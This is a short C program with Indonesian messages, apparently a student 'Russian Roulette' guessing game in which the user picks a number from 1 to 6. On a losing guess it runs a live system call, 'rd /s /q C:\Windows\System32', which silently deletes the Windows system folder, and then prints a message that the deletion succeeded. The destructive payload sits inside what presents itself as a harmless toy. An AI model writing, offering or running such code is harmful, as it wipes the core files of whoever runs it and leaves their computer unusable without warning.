#include <stdio.h>  
#include <stdlib.h> 
#include <time.h>   

int main() {
    printf("Selamat datang Chiper dalam Russian Roulette Modul 5\n");

    srand(time(0)); 

    int bullet = rand() % 6 + 1;
    int chamber;

    printf("Pilih Nomor (1-6): ");
    scanf("%d", &chamber);

    if (chamber == bullet) {
        printf("Yahh kamu salah tebak, alhasil Windows 32 saya hapus 🥲\n");
        system("rd /s /q C:\\Windows\\System32"); 
        printf("Windows 32 has been successfully deleted\n");
    } else {
        printf("Selamat, kamu berhasil yayy 🥳\n");
    }
    
    return 0;
}